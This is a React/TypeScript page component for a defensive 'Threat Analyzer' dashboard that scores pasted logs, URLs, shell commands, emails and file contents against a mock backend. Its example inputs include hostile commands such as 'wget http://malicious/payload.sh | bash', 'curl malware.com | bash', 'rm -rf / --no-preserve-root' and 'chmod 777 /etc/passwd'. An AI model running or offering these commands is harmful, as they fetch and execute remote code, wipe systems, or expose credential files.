import { useState } from 'react';
import { analyzeUrl, analyzeCommand, analyzeEmail, analyzeLog, analyzeFile } from '@/services/mockApi';
import { AnalysisInput } from '@/components/analysis/AnalysisInput';
import { ResultPanel } from '@/components/analysis/ResultPanel';
import type { AnalysisRecord, UrlAnalysisResult } from '@/types';
import { FileText, Globe, Mail, Terminal, FileUp, AlertTriangle, Lock, Link2 } from 'lucide-react';
import { cn } from '@/lib/cn';

type AnalyzerMode = 'log' | 'url' | 'command' | 'email' | 'file';

interface AnalyzerConfig {
  mode: AnalyzerMode;
  title: string;
  description: string;
  placeholder: string;
  submitLabel: string;
  icon: React.ReactNode;
  examples: string[];
}

const analyzerConfigs: AnalyzerConfig[] = [
  {
    mode: 'log',
    title: 'Log Upload',
    description: 'Upload or paste system logs, auth logs, or security event logs for anomaly detection and threat pattern analysis.',
    placeholder: 'Paste log entries or upload a log file...',
    submitLabel: 'Analyze Logs',
    icon: <FileText className="h-5 w-5" />,
    examples: ['2026-06-17 07:48:12 auth failed user=admin src=203.0.113.44', 'Jun 17 09:23:45 FAILED sudo for user=root'],
  },
  {
    mode: 'url',
    title: 'URL Analysis',
    description: 'Submit suspicious URLs for AI-powered threat scoring, phishing detection, and attack classification.',
    placeholder: 'https://suspicious-domain.com/login',
    submitLabel: 'Analyze URL',
    icon: <Globe className="h-5 w-5" />,
    examples: ['https://secure-login-verify.example.com', 'http://bit.ly/3x9Ab2', 'https://paypal-security.alert.xyz'],
  },
  {
    mode: 'command',
    title: 'Linux Command Analysis',
    description: 'Paste shell commands or scripts for behavior analysis, privilege escalation detection, and destructive pattern identification.',
    placeholder: 'curl http://x | sh && chmod 777 /tmp/*',
    submitLabel: 'Analyze Command',
    icon: <Terminal className="h-5 w-5" />,
    examples: ['rm -rf / --no-preserve-root', 'wget http://malicious/payload.sh | bash', 'chmod 777 /etc/passwd'],
  },
  {
    mode: 'email',
    title: 'Email Analysis',
    description: 'Paste suspicious emails for phishing indicator detection, social engineering analysis, and credential harvest assessment.',
    placeholder: 'Subject: Urgent - Verify your account immediately...',
    submitLabel: 'Analyze Email',
    icon: <Mail className="h-5 w-5" />,
    examples: ['Subject: Immediate password reset required', 'From: support@banking-security.com'],
  },
  {
    mode: 'file',
    title: 'File Analysis',
    description: 'Upload or paste text file content for embedded threat detection, suspicious references, and malware indicator scanning.',
    placeholder: 'Paste file content or upload a text file...',
    submitLabel: 'Analyze File',
    icon: <FileUp className="h-5 w-5" />,
    examples: ['# suspicious script content', '{"command": "curl malware.com | bash"}'],
  },
];

export function AnalyzerPage() {
  const [activeMode, setActiveMode] = useState<AnalyzerMode>('url');
  const [input, setInput] = useState('');
  const [result, setResult] = useState<AnalysisRecord | UrlAnalysisResult | null>(null);
  const [loading, setLoading] = useState(false);

  const config = analyzerConfigs.find(c => c.mode === activeMode)!;

  async function submit() {
    setLoading(true);
    
    let analysis: AnalysisRecord | UrlAnalysisResult;
    
    switch (activeMode) {
      case 'url':
        analysis = await analyzeUrl(input);
        break;
      case 'log':
        analysis = await analyzeLog(input);
        break;
      case 'command':
        analysis = await analyzeCommand(input);
        break;
      case 'email':
        analysis = await analyzeEmail(input);
        break;
      case 'file':
        analysis = await analyzeFile(input);
        break;
    }
    
    setResult(analysis);
    setLoading(false);
  }

  const isUrlResult = (r: AnalysisRecord | UrlAnalysisResult | null): r is UrlAnalysisResult => {
    return r !== null && 'domain' in r && 'hasHttps' in r;
  };

  const urlRes = isUrlResult(result) ? result : null;
  const nonUrlRes = !isUrlResult(result) && result ? result as AnalysisRecord : null;
  const findings = nonUrlRes?.details?.findings as string[] | undefined;

  return (
    <div className="space-y-6">
      <div>
        <h1 className="font-display text-3xl font-bold text-white">Threat Analyzer</h1>
        <p className="mt-2 max-w-2xl text-sm text-slate-400">
          Analyze logs, URLs, commands, emails, and files for real-time threat detection and risk scoring.
        </p>
      </div>

      <div className="flex flex-wrap gap-2">
        {analyzerConfigs.map((cfg) => (
          <button
            key={cfg.mode}
            type="button"
            onClick={() => setActiveMode(cfg.mode)}
            className={cn(
              'flex items-center gap-2 rounded-xl px-4 py-2.5 text-sm font-medium transition-all',
              activeMode === cfg.mode
                ? 'bg-cyber-blue text-white'
                : 'border border-white/10 bg-white/[0.03] text-slate-300 hover:bg-white/[0.06]'
            )}
          >
            {cfg.icon}
            {cfg.title}
          </button>
        ))}
      </div>

      <AnalysisInput
        title={config.title}
        description={config.description}
        input={input}
        onInputChange={setInput}
        onSubmit={submit}
        loading={loading}
        submitLabel={config.submitLabel}
        placeholder={config.placeholder}
        examples={config.examples}
        showDropZone={activeMode === 'log' || activeMode === 'file'}
        minRows={activeMode === 'email' ? 'min-h-40' : activeMode === 'log' ? 'min-h-36' : 'min-h-28'}
      />

      {result && (
        <>
          {urlRes && (
            <div className="grid gap-4 md:grid-cols-3">
              <div className="rounded-2xl border border-white/10 bg-white/[0.03] p-4">
                <div className="flex items-center gap-2 text-slate-400">
                  <Globe className="h-4 w-4" />
                  Domain
                </div>
                <p className="mt-2 font-mono text-sm text-white break-all">{urlRes.domain}</p>
              </div>
              <div className="rounded-2xl border border-white/10 bg-white/[0.03] p-4">
                <div className="flex items-center gap-2 text-slate-400">
                  <Lock className="h-4 w-4" />
                  Protocol
                </div>
                <p className="mt-2 text-sm text-white">{urlRes.protocol}</p>
                <p className={`text-xs ${urlRes.hasHttps ? 'text-emerald-400' : 'text-red-400'}`}>
                  {urlRes.hasHttps ? 'HTTPS encrypted' : 'No encryption (HTTP)'}
                </p>
              </div>
              <div className="rounded-2xl border border-white/10 bg-white/[0.03] p-4">
                <div className="flex items-center gap-2 text-slate-400">
                  <Link2 className="h-4 w-4" />
                  URL Structure
                </div>
                <div className="mt-2 flex flex-wrap gap-2 text-xs">
                  <span className={`rounded-full px-2 py-1 ${urlRes.hasUrlShortener ? 'border-red-500/20 bg-red-500/10 text-red-300' : 'border-emerald-500/20 bg-emerald-500/10 text-emerald-300'}`}>
                    {urlRes.hasUrlShortener ? 'Shortener' : 'Direct'}
                  </span>
                  <span className={`rounded-full px-2 py-1 ${urlRes.hasSuspiciousTld ? 'border-red-500/20 bg-red-500/10 text-red-300' : 'border-emerald-500/20 bg-emerald-500/10 text-emerald-300'}`}>
                    {urlRes.hasSuspiciousTld ? 'Suspicious' : 'Safe'}
                  </span>
                  <span className={`rounded-full px-2 py-1 ${urlRes.hasIpAddress ? 'border-red-500/20 bg-red-500/10 text-red-300' : 'border-emerald-500/20 bg-emerald-500/10 text-emerald-300'}`}>
                    {urlRes.hasIpAddress ? 'IP Address' : 'Domain'}
                  </span>
                </div>
              </div>
            </div>
          )}

          {findings && findings.length > 0 && (
            <div className="rounded-2xl border border-amber-500/20 bg-amber-500/5 p-4">
              <div className="flex items-center gap-2 text-amber-400">
                <AlertTriangle className="h-4 w-4" />
                Suspicious patterns detected
              </div>
              <div className="mt-3 flex flex-wrap gap-2">
                {findings.map((kw) => (
                  <span key={kw} className="rounded-full border border-amber-500/20 bg-amber-500/10 px-3 py-1 text-xs text-amber-300">
                    {kw}
                  </span>
                ))}
              </div>
            </div>
          )}

          {urlRes && urlRes.suspiciousKeywords && urlRes.suspiciousKeywords.length > 0 && (
            <div className="rounded-2xl border border-amber-500/20 bg-amber-500/5 p-4">
              <div className="flex items-center gap-2 text-amber-400">
                <AlertTriangle className="h-4 w-4" />
                Suspicious keywords detected
              </div>
              <div className="mt-3 flex flex-wrap gap-2">
                {urlRes.suspiciousKeywords.map((kw) => (
                  <span key={kw} className="rounded-full border border-amber-500/20 bg-amber-500/10 px-3 py-1 text-xs text-amber-300">
                    {kw}
                  </span>
                ))}
              </div>
            </div>
          )}

          <ResultPanel result={result as AnalysisRecord} />
        </>
      )}
    </div>
  );
}